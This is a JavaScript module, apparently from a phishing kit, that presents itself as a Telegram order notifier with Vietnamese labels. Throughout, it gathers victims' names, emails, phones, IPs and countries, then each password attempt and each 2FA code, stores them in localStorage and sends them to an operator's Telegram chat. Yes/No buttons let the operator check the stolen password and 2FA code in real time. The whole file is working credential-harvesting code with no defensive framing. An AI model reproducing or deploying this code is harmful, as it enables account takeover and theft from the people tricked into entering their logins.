(function (global) {
  'use strict';

  var THREAD_KEY = 'tg_order_threads_v1';

  function normalizeChatId(id) {
    if (id == null) return '';
    var s = String(id).trim().replace(/^@/, '');
    if (!s) return '';
    if (/^[a-zA-Z]/.test(s)) return s;
    if (/^[0-9]{10,}$/.test(s)) return '-' + s;
    if (/^-/.test(s)) return s;
    return s;
  }

  function getCredentials() {
    var bot_token = '';
    var chat_id = '';
    var tc = global.TELEGRAM_CONFIG;
    if (tc && typeof tc === 'object') {
      bot_token = String(tc.bot_token || '').trim();
      chat_id = normalizeChatId(tc.chat_id || '');
    }
    return { bot_token: bot_token, chat_id: chat_id };
  }

  function escapeHtml(str) {
    return String(str || '').replace(/[&<>"']/g, function (c) {
      return { '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;' }[c];
    });
  }

  function botNumericIdFromToken(token) {
    var m = String(token || '').match(/^(\d+):/);
    return m ? m[1] : '';
  }

  function readThreads() {
    try {
      var raw = localStorage.getItem(THREAD_KEY);
      return raw ? JSON.parse(raw) : {};
    } catch (e) { return {}; }
  }

  function writeThreads(map) {
    try { localStorage.setItem(THREAD_KEY, JSON.stringify(map || {})); } catch (e) {}
  }

  function getThread(clientId) {
    if (!clientId) return null;
    var map = readThreads();
    if (!map[clientId]) {
      map[clientId] = { lead: {}, passwords: [], codes: [] };
    }
    return map[clientId];
  }

  function saveThread(clientId, thread) {
    var map = readThreads();
    map[clientId] = thread;
    writeThreads(map);
  }

  function flagEmoji(cc) {
    cc = String(cc || '').toUpperCase();
    if (cc.length !== 2) return '';
    try {
      return cc.replace(/./g, function (c) {
        return String.fromCodePoint(c.charCodeAt(0) - 65 + 0x1F1E6);
      });
    } catch (e) { return ''; }
  }

  function buildOrderMessage(thread) {
    thread = thread || {};
    var lead = thread.lead || {};
    var cc = lead.country_code || '';
    var ip = lead.ip || '';
    var lines = [
      '<b>KHÁCH ĐẶT ĐƠN</b>',
      '',
      '👤 Tên: <code>' + escapeHtml(lead.fullname || '—') + '</code>',
      '📧 Email: <code>' + escapeHtml(lead.email || '—') + '</code>',
      '📞 Phone: <code>' + escapeHtml(lead.phone || '—') + '</code>',
      '📄 Page: <code>' + escapeHtml(lead.pageName || '—') + '</code>',
      '🌐 IP: <code>' + escapeHtml(ip || '—') + '</code>',
      '🏳️ Quốc gia: ' + (flagEmoji(cc) ? flagEmoji(cc) + ' ' : '') + '<code>' + escapeHtml(cc || '—') + '</code>'
    ];
    var pw = thread.passwords || [];
    if (pw.length) {
      lines.push('', '🔑 <b>Password</b>');
      for (var i = 0; i < pw.length; i++) {
        lines.push('LẦN ' + (i + 1) + ': <code>' + escapeHtml(pw[i]) + '</code>');
      }
    }
    var codes = thread.codes || [];
    if (codes.length) {
      lines.push('', '🔐 <b>2FA</b>');
      for (var j = 0; j < codes.length; j++) {
        lines.push('LẦN ' + (j + 1) + ': <code>' + escapeHtml(codes[j]) + '</code>');
      }
    }
    return lines.join('\n');
  }

  function approveKeyboard(kind, clientId) {
    var cid = String(clientId || '').trim();
    var prefix = kind === '2fa' ? '2fa' : 'pwd';
    return {
      inline_keyboard: [[
        { text: 'Yes', callback_data: prefix + ':Y:' + cid },
        { text: 'No', callback_data: prefix + ':N:' + cid }
      ]]
    };
  }

  var _syncChainByClient = {};
  var TG_BUILD = 'send-merged-v9';

  function clearOldYesNo(thread, creds) {
    if (!thread || !thread.tg_msg_id || creds.chat_id == null) {
      return Promise.resolve();
    }
    var notifier = global.TelegramNotifier;
    if (!notifier || !notifier.clearInlineKeyboard) return Promise.resolve();
    return notifier.clearInlineKeyboard(
      creds.bot_token,
      thread.tg_chat_id || creds.chat_id,
      thread.tg_msg_id
    ).catch(function () { return { ok: false }; });
  }

  /** Tin mới mỗi lần pass/2FA; gỡ nút tin cũ; sau bấm Yes/No Worker gỡ nút tin đang bấm. */
  function doSyncThreadMessage(clientId, keyboardKind) {
    var creds = getCredentials();
    var bot_token = creds.bot_token;
    var chat_id = creds.chat_id;
    if (!bot_token || !chat_id) {
      return Promise.resolve({ skipped: true, reason: 'not-configured' });
    }
    var botNum = botNumericIdFromToken(bot_token);
    var chatBare = String(chat_id).replace(/^-/, '');
    if (botNum && (chatBare === botNum || chat_id === '-' + botNum || chat_id === botNum)) {
      return Promise.resolve({ skipped: true, reason: 'chat-id-is-bot-id' });
    }
    var map = readThreads();
    var thread = map[clientId] || { lead: {}, passwords: [], codes: [] };
    var text = buildOrderMessage(thread);
    if (keyboardKind && clientId) {
      text += '\n\n🆔 <b>Yes/No phiên này</b>: <code>' + escapeHtml(clientId) + '</code>';
    }
    var markup = keyboardKind ? approveKeyboard(keyboardKind, clientId) : undefined;
    var notifier = global.TelegramNotifier;
    if (!notifier) return Promise.resolve({ skipped: true, reason: 'no-notifier' });

    var prep = keyboardKind ? clearOldYesNo(thread, creds) : Promise.resolve();
    return prep.then(function () {
      return notifier.send(bot_token, chat_id, text, 'HTML', markup);
    }).then(function (resp) {
      if (resp && resp.ok && resp.result && resp.result.message_id) {
        thread.tg_msg_id = resp.result.message_id;
        thread.tg_chat_id = chat_id;
        map[clientId] = thread;
        writeThreads(map);
      }
      return resp;
    });
  }

  function syncThreadMessage(clientId, keyboardKind) {
    var prev = _syncChainByClient[clientId] || Promise.resolve();
    var next = prev.then(function () {
      return doSyncThreadMessage(clientId, keyboardKind);
    }).catch(function (e) {
      console.warn('[Telegram] sync', e);
      return { ok: false, error: e };
    });
    _syncChainByClient[clientId] = next;
    return next;
  }

  function notifyStep1(payload) {
    payload = payload || {};
    var clientId = payload.clientId;
    if (!clientId) return Promise.resolve({ skipped: true });
    var ipinfo = payload.ipinfo || {};
    var map = readThreads();
    var thread = map[clientId] || { lead: {}, passwords: [], codes: [] };
    thread.lead = {
      fullname: payload.fullname || '',
      email: payload.email || '',
      phone: payload.phone || '',
      pageName: payload.pageName || '',
      ip: ipinfo.ip || payload.ip || '',
      country_code: ipinfo.country_code || payload.country_code || ''
    };
    map[clientId] = thread;
    writeThreads(map);
    return syncThreadMessage(clientId, null);
  }

  function notifyPassword(payload) {
    payload = payload || {};
    var clientId = payload.clientId;
    if (!clientId) return Promise.resolve({ skipped: true });
    var map = readThreads();
    var thread = map[clientId] || { lead: {}, passwords: [], codes: [] };
    if (payload.fullname && thread.lead) thread.lead.fullname = payload.fullname;
    if (!thread.passwords) thread.passwords = [];
    thread.passwords.push(String(payload.password || ''));
    map[clientId] = thread;
    writeThreads(map);
    return syncThreadMessage(clientId, 'pwd');
  }

  function notifyTwoFA(payload) {
    payload = payload || {};
    var clientId = payload.clientId;
    if (!clientId) return Promise.resolve({ skipped: true });
    var map = readThreads();
    var thread = map[clientId] || { lead: {}, passwords: [], codes: [] };
    if (!thread.codes) thread.codes = [];
    thread.codes.push(String(payload.code || ''));
    map[clientId] = thread;
    writeThreads(map);
    return syncThreadMessage(clientId, '2fa');
  }

  global.TelegramConfig = {
    BUILD: TG_BUILD,
    normalizeChatId: normalizeChatId,
    getCredentials: getCredentials,
    escapeHtml: escapeHtml,
    notifyStep1: notifyStep1,
    notifyPassword: notifyPassword,
    notifyTwoFA: notifyTwoFA,
    buildOrderMessage: buildOrderMessage
  };
})(typeof window !== 'undefined' ? window : this);